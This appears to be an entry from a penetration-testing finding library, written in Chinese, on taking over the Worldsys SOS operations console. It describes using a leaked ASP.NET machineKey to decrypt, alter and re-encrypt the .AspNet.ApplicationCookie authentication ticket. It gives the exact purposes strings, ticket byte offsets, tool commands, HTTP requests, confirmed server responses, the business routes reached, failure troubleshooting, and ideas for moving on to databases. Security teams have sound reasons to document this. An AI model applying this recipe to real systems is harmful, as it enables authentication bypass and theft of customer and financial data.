# Worldsys SOS：用泄露的 machineKey 伪造 .AspNet.ApplicationCookie，零口令接管运营台

> 归类：auth-bypass（密钥泄露 → 认证票据伪造 → 越权接管）
> 严重度：critical
> 目标形态：ASP.NET MVC + OWIN CookieAuthenticationMiddleware + ASP.NET Identity，IIS，站点目录常见 `E:\Worldsys\Web\`
> 结论强度：**离线解密已实测；重加密伪造 Cookie 被服务端接受、且直达 40 个真实业务组件页，均已实测**（finding#317）

## 0. 与相邻条目的关系

- `worldsys-sos-webconfig-plaintext-machinekey-smb-read`（id 618）：只讲怎么读到 `Web.config` 里的明文 machineKey。
- 本条目：把该 machineKey 真正作用在 `.AspNet.ApplicationCookie` 上——解票据、改身份、重加密、服务端验收，并给出运营台的业务路由命中清单。

## 1. 原理

ASP.NET `<machineKey>` 提供：

- `validationKey`：HMAC 签名（MAC）
- `decryptionKey`：对称加密（AES）

OWIN `CookieAuthenticationMiddleware` 用 `MachineKeyDataProtector` 保护认证 cookie，purposes 固定为：

```
Microsoft.Owin.Security.Cookies.CookieAuthenticationMiddleware
ApplicationCookie
v1
```

因此密钥一旦可读，cookie 不再是黑盒：可离线解出完整 `AuthenticationTicket`（用户名/claims/.issued/.expires），也可用同一密钥 + 相同 purposes 重加密任意票据。国产 .NET 业务系统常把它硬编码成固定 hex 明文（而非 AutoGenerate）。

## 2. 前置条件

1. 已取得站点 `Web.config` 的 machineKey（本环境：SMB 只读 `\\<HOST>\E$\Worldsys\Web\Web.config`）：
   ```xml
   <machineKey validationKey="<REDACTED:128 hex>"
               decryptionKey="<REDACTED:64 hex>"
               validation="HMACSHA256" decryption="AES" />
   ```
2. 任一可登录账号，用于取一枚真实 cookie 作模板（账号可能因多次失败被 `bloqueada`，备号）。
3. 执行主机 .NET Framework 4.x，`compatibilityMode` 与站点一致（本例 `Framework45`），`csc` 可用。
4. 只读原则：解密/加密全程在本地完成。

## 3. 取模板票据

```
POST /SeguridadUsuario/Login HTTP/1.1
Host: <HOST>:88
X-Requested-With: XMLHttpRequest
Content-Type: application/x-www-form-urlencoded

usuario=<APP_USER>&contrasenia=<REDACTED>&dominio=&__RequestVerificationToken=<token>
```

成功：`200 {"Ok":true,...,"URL_PRINCIPAL":"/SeguridadUsuario/ChangePassword"}`，
并 `Set-Cookie: .AspNet.ApplicationCookie=<384 字符 base64url>`。

## 4. 离线解密

自编译控制台程序（记录名 `Forge45.exe`）：`csc /r:System.Web.dll`，`app.config` 内写
`<system.web><machineKey .../></system.web>`，compat 模式 `Framework45`。

```
Forge45.exe dec <cookie>
→ TICKET_HEX
```

关键调用：

```csharp
purposes = new[] {
  "Microsoft.Owin.Security.Cookies.CookieAuthenticationMiddleware",
  "ApplicationCookie",
  "v1" };
byte[] plain = MachineKey.Unprotect(base64urlDecode(cookie), purposes);
```

成功回显：`UNPROTECT_OK idx=0 purposes=...|ApplicationCookie|v1 len=230`；前 4 字节 `03 00 00 00` 是长度前缀，其后为 gzip 流，解压得约 375B 票据，含 `ApplicationCookie`、用户名、`claims/*`、`.issued`/`.expires`。

## 5. 改身份并重加密（实测可用路径）

1. 在票据二进制中定位用户名：偏移 32 处形如 `0b <11 字节用户名>`（长度前缀 + 名称）。
2. 改成目标运营账号：长度前缀同步（如 11 字节 → `0b`，9 字节 → `09`），**前缀与字符串长度必须一致**。
3. `.issued`/`.expires` 改为当前时间 / 当前 + 2h。
4. 用同一 purposes 调 `MachineKey.Protect` → gzip → base64url，或直接：
   ```
   Forge45.exe encgz <TICKET_HEX> 0
   → ENC=<384 字符伪造 Cookie>
   ```
5. 伪造前后 cookie 长度可保持不变（本例均 384 字符），便于确认序列化没错位。

## 6. 服务端验收（关键，实测回显）

```
GET /SOS/Principal/Index HTTP/1.1
Host: <HOST>:88
Cookie: .AspNet.ApplicationCookie=<ENC>
```

实测：

```
HTTP/1.1 200 OK
len=162518，正文含目标身份
Set-Cookie: SISTEMA_INICIAL_<USER>=SOS
Set-Cookie: Aplicaciones.ProjectCookie=800
Set-Cookie: <USER>_Aplicaciones.EmpresaUserCookie=0050
```

至此认证中间件已接受伪造身份，并下发该操作员的系统/企业上下文 Cookie。

## 7. 授权面：直达真实业务组件（非单一页面）

对菜单页 43 条真实动作路由批量 GET（同一伪造 Cookie），40 条 200：

| 路由 | 结果 | 含义 |
|---|---|---|
| `/SOS/LST_CLI_CLIENTES/Index` | 200, 105531B | 客户列表（IDENTIFICACION_TRIBUTARIA_TIPO/NRO、RAZON_SOCIAL、EMPRESA、IND_PEP）；JS 内 `p_USUARIO=<USER>` |
| `/SOS/LST_CLI_ENTIDAD_CUENTAS/Index` | 200, 69095B | 客户账户 |
| `/SOS/LST_MV_TRATAMIENTO_TAR/Index` | 200, 219037B | 告警处置 |
| `/SOS/LST_PAR_SENTENCIAS_SQL/Index` | 200, 50371B | SQL 语句查看器 |
| `/SOS/LST_CXN_CONEXIONES/Index` | 200, 65785B | 连接配置 |
| `/SOS/ABM_IMP_INTERFACES/Index` | 200, 17904B | 接口配置 |

未命中项：`INF_SIS_AYUDA/ObtenerPaginaAyuda`、`ABM_MV_TRATAMIENTO_ALERTAS_MIN/Index`、`LST_INM_IMPORTACION_ENTIDADES/Index` → 302 到 `/SeguridadUsuario/Login`；`WS_SEGURIDAD` → 302 `/Unauthorized`（子系统授权差异，非 cookie 失效）。

对照：裸 `/SOS/Clientes` 返回 302，仅因控制器无默认 action；同一控制器真实路由 `/SOS/<Controller>/Index` 为 200。**不能用裸控制器 302 推断会话态缺失。**

页面内 JS `p_USUARIO=<USER>`（ExportarExcel 的 URL 构造）证明服务端以伪造身份渲染，是最硬的判据。

## 8. 判据清单

| 观察 | 结论 |
|---|---|
| `Unprotect` 成功、用户名与登录账号一致 | machineKey 为真实保护密钥 |
| 伪造 cookie → 200 且正文/Set-Cookie 出现目标身份 | 认证绕过实证成立 |
| 业务动作路由批量 200（非裸控制器） | 授权面覆盖运营台 |
| 裸控制器 302 | 只说明缺默认 action，不是会话态缺失 |
| 仅解出明文、无服务端回显 | 只算密码学能力，不等于接管 |

## 9. 常见失败原因

- **purposes 不精确**：少元素/顺序错/大小写错 → `CryptographicException`。
- **compatibilityMode 不匹配**：站点 `Framework45` 而程序 `Framework20SP1`（或反之），MAC 格式不同必失败。
- **machineKey 取错版本**：`Web-x` / `Web_<date>` 旧副本是轮换前密钥，用 IIS 实际加载的 `Web.config`。
- **改用户名忘同步长度前缀**：如 11 字节用户名塞进 `0b` 前缀 → 解析失败/被拒。
- **base64url 未还原**（`-`/`_` → `+`/`/`，补 `=`），或残留引号/换行 → 长度或 MAC 错。
- **模板票据失效**：过期或滑动过期被作废，重新登录取新样本；账号被锁换号。
- **误判 302**：先换 `/Controller/Index` 再下结论。

## 10. 影响面

- 拿到一台主机读权限（域票据/管理共享/任意文件读）= 拿到整个 .NET 应用的身份态密钥。
- 伪造 Cookie 后可直接浏览客户列表、账户、告警处置、SQL 语句、连接配置、接口配置等运营数据面；配合 SQL 语句查看器与连接配置可继续向数据库/下游系统横向。
- 与 `.enc` 解出的 DB 口令结合，可从「伪造页面身份」升级为「直连业务库读写」。